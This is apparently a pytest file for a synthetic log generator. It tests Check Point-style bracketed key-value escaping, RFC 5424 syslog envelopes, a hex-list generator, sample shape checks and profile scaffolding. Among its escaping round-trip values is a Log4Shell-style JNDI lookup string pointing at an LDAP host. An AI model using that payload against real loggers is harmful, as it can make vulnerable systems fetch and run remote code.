r"""Bracket-style KV (Check Point Log Exporter) and the RFC 5424 envelope.

Escaping rules under test: inside the double quotes, `"`, `\` and `]` get a backslash in front;
`;` is not escaped. The real samples show `\]` (policy tag); `"` and `\` follow RFC 5424
SD-PARAM-VALUE and have no sample evidence.
"""

from __future__ import annotations

import random
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import pytest
import yaml

from synthlog.env.lab_default import Device
from synthlog.errors import InputError, ValidationFailed
from synthlog.profiles import loader
from synthlog.profiles.scaffold import BRACKET_BODY, SampleText, build_draft
from synthlog.profiles.schema import KvBody, Profile, ValueSpec
from synthlog.render.engine import Engine
from synthlog.render.formats import envelope as envelope_format
from synthlog.render.formats.kv import KvItem, format_kv
from synthlog.render.generators import GenState, generate
from synthlog.validate.parsers import envelope
from synthlog.validate.parsers.kv import KvParseError, parse_kv
from synthlog.validate.shape import check_shape

BRACKET = KvBody(
    type="kv",
    quote_mode="always",
    pair_sep="; ",
    assign=":",
    prefix="[",
    suffix="]",
    escape={"\\": "\\\\", '"': '\\"', "]": "\\]"},
)
WHEN = datetime(2026, 11, 30, 7, 5, 12, tzinfo=UTC)
GW = Device(id="cp-gw-01", hostname="CP-GW-01", serial="S", source_ip="192.0.2.9", procid=16953)


def kv(*pairs: tuple[str, Any]) -> str:
    return format_kv(BRACKET, [KvItem(k, "str", "auto", v) for k, v in pairs])


# --- body: escaping ---------------------------------------------------------------------------


def test_every_value_is_quoted_in_brackets():
    assert kv(("a", "x"), ("b", 5), ("c", True)) == '[a:"x"; b:"5"; c:"true"]'


def test_empty_and_missing_values_are_empty_quotes():
    assert kv(("a", ""), ("b", None)) == '[a:""; b:""]'


@pytest.mark.parametrize(
    ("value", "written"),
    [
        ('say "hi"', r"say \"hi\""),
        ("a;b; c", "a;b; c"),  # a semicolon sits inside the quotes and stays as is
        ("tail]", r"tail\]"),
        ("[open]", r"[open\]"),
        ("C:\\dir\\", r"C:\\dir\\"),
        ("\\]", r"\\\]"),  # one pass: the backslash is doubled, then the bracket escaped
        ('\\"', r"\\\""),
        ("a=b c:d", "a=b c:d"),
    ],
)
def test_escaping_written_form(value, written):
    assert kv(("k", value)) == f'[k:"{written}"]'


@pytest.mark.parametrize(
    "value",
    [
        "plain",
        "",
        'say "hi"',
        "a; b;c",
        "]",
        'x]; y:"z"',
        "\\",
        "\\\\",
        "\\]",
        "ends with backslash\\",
        'q"\\];',
        "${jndi:ldap://203.0.113.77:1389/Exploit}",
        " padded ",
    ],
)
def test_escaped_values_parse_back_to_the_original(value):
    text = kv(("a", "first"), ("k", value), ("z", "last"))
    pairs = parse_kv(text, BRACKET)
    assert [(p.key, p.value, p.quoted) for p in pairs] == [
        ("a", "first", True),
        ("k", value, True),
        ("z", "last", True),
    ]


def test_parser_reads_an_unescaped_closing_bracket_inside_a_value():
    # One real sample writes the policy tag without the backslash.
    pairs = parse_kv('[a:"policy_name=P]"; b:"1"]', BRACKET)
    assert [(p.key, p.value) for p in pairs] == [("a", "policy_name=P]"), ("b", "1")]


def test_parser_accepts_trailing_blanks_and_a_trailing_separator():
    assert [p.value for p in parse_kv('[a:"1"; b:"2"]  \t', BRACKET)] == ["1", "2"]
    assert [p.value for p in parse_kv('[a:"1"; b:"2";]', BRACKET)] == ["1", "2"]


def test_parser_rejects_broken_bodies():
    with pytest.raises(KvParseError):
        parse_kv('[a:"never closed]', BRACKET)
    with pytest.raises(KvParseError):
        parse_kv('[a:"1"b:"2"]', BRACKET)


def test_key_order_and_duplicate_keys_are_kept():
    pairs = parse_kv('[layer:"A"; x:"1"; layer:"B"]', BRACKET)
    assert [(p.key, p.value) for p in pairs] == [("layer", "A"), ("x", "1"), ("layer", "B")]


# --- envelope: RFC 5424 -----------------------------------------------------------------------


def profile(envelope_data: dict[str, Any], fields: list[dict[str, Any]] | None = None) -> Profile:
    return Profile.model_validate(
        {
            "id": "acme.box.log",
            "vendor": "Acme",
            "product": "Box",
            "log_type": "log",
            "provenance": {"samples": ["synthlog:samples/x.log"]},
            "format": {
                "envelope": envelope_data,
                "body": {
                    "type": "kv",
                    "quote_mode": "always",
                    "pair_sep": "; ",
                    "assign": ":",
                    "prefix": "[",
                    "suffix": "]",
                    "escape": BRACKET.escape,
                },
            },
            "fields": fields or [{"name": "a", "const": "1"}],
        }
    )


def render(p: Profile, device: Device = GW) -> str:
    return Engine(p, random.Random(1)).render(device, {}, WHEN).line


def test_rfc5424_line_layout():
    p = profile(
        {
            "type": "rfc5424",
            "facility": 16,
            "severity": 6,
            "timezone": "utc",
            "app_name": {"const": "CheckPoint"},
            "procid": {"from": "device.procid"},
        }
    )
    assert render(p) == '<134>1 2026-11-30T07:05:12Z CP-GW-01 CheckPoint 16953 - [a:"1"]'


def test_rfc5424_unset_header_fields_are_nil():
    line = render(profile({"type": "rfc5424"}))
    assert line == '<14>1 2026-11-30T07:05:12Z CP-GW-01 - - - [a:"1"]'


def test_rfc5424_timestamp_in_the_device_zone_and_msgid():
    device = GW.model_copy(update={"tz_offset": "+0700"})
    p = profile({"type": "rfc5424", "msgid": {"const": "ID47"}, "hostname": {"const": "h 1"}})
    assert render(p, device) == '<14>1 2026-11-30T14:05:12+07:00 h1 - - ID47 [a:"1"]'


def test_rfc5424_severity_from_a_field():
    p = profile(
        {"type": "rfc5424", "facility": 1, "severity": {"from": "event.s", "map": {"hi": 3}}},
        [{"name": "s", "const": "hi"}],
    )
    assert render(p).startswith("<11>1 ")


def test_rfc5424_needs_a_time():
    with pytest.raises(InputError):
        envelope_format.wrap(profile({"type": "rfc5424"}).format.envelope, 6, "x")


def test_envelope_parser_splits_rfc5424():
    line = '<134>1 2026-11-30T07:05:12Z CP-GW-01 CheckPoint 16953 - [a:"1"]'
    assert envelope.split(line) == ("rfc5424", '[a:"1"]')
    assert envelope.rfc5424_header(line) == {
        "timestamp": "2026-11-30T07:05:12Z",
        "hostname": "CP-GW-01",
        "app_name": "CheckPoint",
        "procid": "16953",
        "msgid": "-",
    }
    # a structured-data message with a message id and a loose timezone still has the header
    assert envelope.split("<85>1 2023-01-13T10:10:16--5:00 h CP-GW - Log [x]").type == "rfc5424"


def test_other_envelopes_are_still_detected():
    assert envelope.split("<14>Dec  4 07:05:09 H1 1,x") == ("rfc3164", "1,x")
    assert envelope.split("<14>x=1") == ("pri", "x=1")
    assert envelope.split("<14>2 not rfc5424") == ("pri", "2 not rfc5424")
    assert envelope.split("x=1") == ("none", "x=1")


def test_rendered_line_round_trips_through_envelope_and_body():
    p = profile(
        {"type": "rfc5424", "facility": 16, "severity": 6, "app_name": {"const": "CheckPoint"}},
        [{"name": "a", "const": 'x"y;z]\\'}, {"name": "b", "const": ""}],
    )
    split = envelope.split(render(p))
    assert split.type == "rfc5424"
    assert [(k.key, k.value) for k in parse_kv(split.body, BRACKET)] == [
        ("a", 'x"y;z]\\'),
        ("b", ""),
    ]


# --- generator hex_list -----------------------------------------------------------------------


def _hex_list(**args: Any) -> str:
    state = GenState(
        rng=random.Random(3), time=WHEN, device_id="d", local_tz=UTC, counters={}, field="f"
    )
    return generate(ValueSpec(gen="hex_list", args=args), state)


def test_hex_list_default_shape():
    value = _hex_list()
    assert value.startswith("{0x") and value.endswith("}") and value.count(",") == 3
    assert _hex_list() == value  # same seed, same value


def test_hex_list_first_number_is_the_event_time():
    first = _hex_list(first_epoch=True).split(",")[0]
    assert int(first[3:], 16) == int(WHEN.timestamp())


def test_hex_list_options():
    assert _hex_list(count=2, bits=4, prefix="", sep=":", wrap="()").count(":") == 1
    with pytest.raises(InputError):
        _hex_list(count=0)


# --- shape check ------------------------------------------------------------------------------

ELASTIC_PATH = "packages/acme/data_stream/log/_dev/test/pipeline/test.log"
ELASTIC_REF = f"elastic-integrations@7500e656:{ELASTIC_PATH}"
HEAD = "<134>1 2026-03-01T10:00:00Z gw1 CheckPoint 1234 - "
LINES = [
    HEAD + '[action:"Accept"; sequencenum:"1"; src:"203.0.113.9"; note:"a; b"; '
    'tag:"x[y=z\\]"; product:"Fw"]',
    HEAD + '[action:"Drop"; sequencenum:"2"; src:"203.0.113.10"; note:""; '
    'tag:"x[y=z\\]"; product:"Fw"]  ',  # trailing blanks, as real devices write
    HEAD + '[action:"Accept"; sequencenum:"3"; src:"203.0.113.11"; note:"c"; '
    'tag:"x[y=z]"; product:"Other"]',  # filtered out by select
]


def _profile_data() -> dict[str, Any]:
    return {
        "id": "acme.box.events",
        "vendor": "Acme",
        "product": "Box",
        "log_type": "events",
        "provenance": {"samples": [ELASTIC_REF], "select": {"product": "Fw"}},
        "format": {
            "envelope": {"type": "rfc5424", "facility": 16, "severity": 6, "timezone": "utc"},
            "body": BRACKET.model_dump(),
        },
        "fields": [
            {"name": "action", "enum": ["Accept", "Drop"]},
            {"name": "sequencenum", "type": "int", "gen": "counter"},
            {"name": "src", "type": "ip", "from": "activity.src.ip"},
            {"name": "note", "enum": ["a; b", ""]},
            {"name": "tag", "const": "x[y=z]"},
            {"name": "product", "const": "Fw"},
        ],
    }


def _check(tmp_path: Path, edit=None):
    sample = tmp_path / "samples" / "elastic-integrations" / "7500e656aaaa" / ELASTIC_PATH
    sample.parent.mkdir(parents=True)
    sample.write_text("\n".join(LINES) + "\n", encoding="utf-8")
    data = _profile_data()
    if edit:
        edit(data)
    path = tmp_path / "p.yaml"
    path.write_text(yaml.safe_dump(data, sort_keys=False), encoding="utf-8")
    return check_shape(loader.load_file(path), str(path), tmp_path / "samples")


def test_shape_check_accepts_bracket_kv_with_rfc5424(tmp_path):
    result = _check(tmp_path)
    assert result.passed and [(u.lines, u.selected, u.unparsed) for u in result.samples] == [
        (3, 2, 0)
    ]


def test_shape_check_flags_a_wrong_envelope_and_unquoted_values(tmp_path):
    def pri_only(data):
        data["format"]["envelope"] = {"type": "pri"}

    with pytest.raises(ValidationFailed) as exc:
        _check(tmp_path, pri_only)
    assert "envelope" in {i["kind"] for i in exc.value.data["issues"]}

    def bare(data):
        data["format"]["body"]["quote_mode"] = "never"

    with pytest.raises(ValidationFailed) as exc:
        _check(tmp_path / "b", bare)
    assert {i["kind"] for i in exc.value.data["issues"]} >= {"value_shape"}


# --- scaffold ---------------------------------------------------------------------------------


def test_scaffold_recognises_check_point_style(tmp_path):
    text = "\n".join(LINES[:2]) + "\n"
    draft = build_draft(
        [SampleText(ELASTIC_REF, text)], "acme.box.events", select={"product": "Fw"}
    )
    data = yaml.safe_load(draft.text)
    assert data["format"]["body"] == BRACKET_BODY
    assert data["format"]["envelope"] == {
        "type": "rfc5424",
        "facility": 16,
        "severity": 6,
        "timezone": "utc",
        "app_name": {"const": "CheckPoint"},
        "procid": {"gen": "int", "args": {"min": 1234, "max": 1234}},
    }
    assert [f["name"] for f in data["fields"]] == [
        "action", "sequencenum", "src", "note", "tag", "product"
    ]  # fmt: skip
    assert draft.envelope == "rfc5424" and draft.fields == 6
    assert all("quote" not in f for f in data["fields"])  # quote_mode always covers them
    assert data["format"]["body"]["escape"] == {"\\": "\\\\", '"': '\\"', "]": "\\]"}


def test_scaffold_still_treats_plain_kv_and_csv_as_before():
    kv_draft = build_draft([SampleText(ELASTIC_REF, "<14>a=1 b=x\n")], "acme.box.events")
    assert yaml.safe_load(kv_draft.text)["format"]["body"] == {
        "type": "kv",
        "quote_mode": "strings",
    }
